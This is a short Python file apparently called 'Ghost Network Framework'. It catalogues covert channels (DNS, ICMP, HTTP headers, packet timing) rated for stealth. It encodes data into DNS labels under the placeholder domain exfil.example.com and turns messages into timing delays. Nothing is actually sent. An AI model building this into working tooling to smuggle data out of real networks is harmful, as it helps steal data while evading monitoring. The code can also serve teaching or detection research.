"""Ghost Network Framework"""
import hashlib,json,base64,random,struct,time

class CovertChannel:
    CHANNEL_TYPES={
        "dns":{"description":"DNS TXT record exfiltration","bandwidth":"Low","stealth":"High",
               "port":53,"protocol":"UDP","max_payload":255},
        "icmp":{"description":"ICMP echo request data hiding","bandwidth":"Low","stealth":"Medium",
                "port":0,"protocol":"ICMP","max_payload":1400},
        "http_headers":{"description":"Data in HTTP header fields","bandwidth":"Medium","stealth":"High",
                        "port":443,"protocol":"TCP","max_payload":8192},
        "timing":{"description":"Inter-packet timing modulation","bandwidth":"Very Low","stealth":"Very High",
                  "port":0,"protocol":"Any","max_payload":1},
    }
    
    def get_channel_info(self,channel_type):
        return self.CHANNEL_TYPES.get(channel_type,{})
    
    def encode_dns_payload(self,data):
        encoded=base64.b32encode(data.encode()).decode().rstrip("=").lower()
        labels=[encoded[i:i+63] for i in range(0,len(encoded),63)]
        return ".".join(labels)+".exfil.example.com"
    
    def decode_dns_payload(self,domain):
        parts=domain.replace(".exfil.example.com","").split(".")
        encoded="".join(parts).upper()
        padding="="*(8-len(encoded)%8) if len(encoded)%8 else ""
        return base64.b32decode(encoded+padding).decode()

class TimingChannel:
    def encode_bit(self,bit,base_delay=0.1,variance=0.05):
        if bit==1: return base_delay+variance
        return base_delay-variance
    
    def encode_message(self,message,base_delay=0.1):
        bits=[]
        for ch in message:
            for i in range(7,-1,-1):
                bits.append((ord(ch)>>i)&1)
        return [self.encode_bit(b,base_delay) for b in bits]
    
    def estimate_transfer_time(self,message_len,base_delay=0.1):
        total_bits=message_len*8
        total_time=total_bits*base_delay
        return {"bits":total_bits,"time_seconds":round(total_time,2),"bps":round(1/base_delay,1)}
